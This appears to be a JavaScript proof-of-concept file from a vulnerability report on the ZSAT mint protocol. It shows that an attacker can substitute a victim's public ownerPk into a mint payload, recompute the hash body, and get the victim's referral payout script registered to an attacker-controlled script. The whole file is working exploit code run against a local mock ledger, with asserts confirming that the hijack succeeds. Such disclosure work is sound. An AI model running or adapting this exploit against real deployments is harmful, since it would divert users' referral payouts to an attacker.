// PoC: anyone can register a referral payout script for someone else's ZSAT address ownerPk.
import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import {
  createMintPayloadV4Browser,
  decodeMintPayloadV4Browser,
  encodeMintPayloadV4Browser,
} from "../src/mint-payload-browser.mjs";
import { computeMintV4Hbody } from "../src/mint-payload-v3.mjs";
import { verifyMintTransaction } from "../src/mint-verifier.mjs";
import { processMintTransaction } from "../../packages/zsat-core/src/state/market-replay-mint.mjs";
import { poseidonHash } from "../../packages/zsat-core/src/rules/note-primitives.mjs";
import { deriveMintSpendSecretFromSeed } from "../src/market-key-derivation-browser.mjs";

const config = JSON.parse(await readFile(new URL("../config.json", import.meta.url), "utf8"));
const victimSpendSecret = 424242n;
const victimOwnerPk = await poseidonHash([victimSpendSecret]); // = ownerPk inside the victim's public zsat1 address
const attackerScript = `0014${"aa".repeat(20)}`;
const buyerSpendSecret = (await deriveMintSpendSecretFromSeed({ seedHex: "42".repeat(32), keyIndex: 0 }))
  .buyerSpendSecret;

const outputs = [
  { sats: config.mint.p2a_marker_sats, scriptHex: config.mint.p2a_marker_script },
  { sats: 0, scriptHex: config.mint.treasury_script },
  { sats: 25000, scriptHex: config.mint.voucher_payout_script ?? config.mint.voucher_pool_script },
];
const seed = await createMintPayloadV4Browser({
  requestedShares: 1,
  outputs,
  config,
  mintedShares: 0,
  buyerSpendSecret,
});
outputs[1].sats = Number(seed.paymentSats);
const record = decodeMintPayloadV4Browser(seed.payload);
record.buyerPk = victimOwnerPk; // attacker substitutes the victim's public ownerPk; no secret needed
record.hbody = String(computeMintV4Hbody({ record, outputs }));
const payload = encodeMintPayloadV4Browser(record);

const txid = "cd".repeat(32);
const ledger = {
  referralBindings: new Map(),
  referrers: new Map(),
  pendingEntitlements: new Map(),
  mintedShares: 0,
  mintedAtomic: 0n,
  burnedAtomic: 0n,
  circulatingAtomic: 0n,
  pendingClaimAtomic: 0n,
  noteCommitments: [],
  knownNoteRootHistory: [],
  mintStartHeight: null,
  mintCloseHeight: null,
};
const events = [];
await processMintTransaction({
  tx: { txid, inputs: [], outputs },
  payload: { type: "MINT", ...record, referral: { referrerPk: "0" } },
  block: { height: 100 },
  txIndex: 0,
  config,
  ledger,
  allowHistorical: false,
  claimAware: true,
  resolved: [{ coinbase: false, prevout: { scriptHex: attackerScript } }],
  events,
  preSeededMintTxids: new Set(),
  historicalRejectedMintTxids: new Set(),
  verifyMint: (args) =>
    verifyMintTransaction({
      payload,
      outputs,
      config,
      mintedShares: args.mintedShares,
      txid,
      referralRewardOwnerPk: args.referralRewardOwnerPk,
    }),
});
assert.equal(events[0].accepted, true, events[0].reason);
const reg = ledger.referrers.get(String(victimOwnerPk));
assert.equal(reg.payoutScriptHex, attackerScript);
console.log("MINT accepted:", events[0].accepted, "shares:", events[0].mintedShares, "paid sats:", seed.paymentSats);
console.log("referrer registry for victim ownerPk -> ", reg.payoutScriptHex, "(attacker script)");
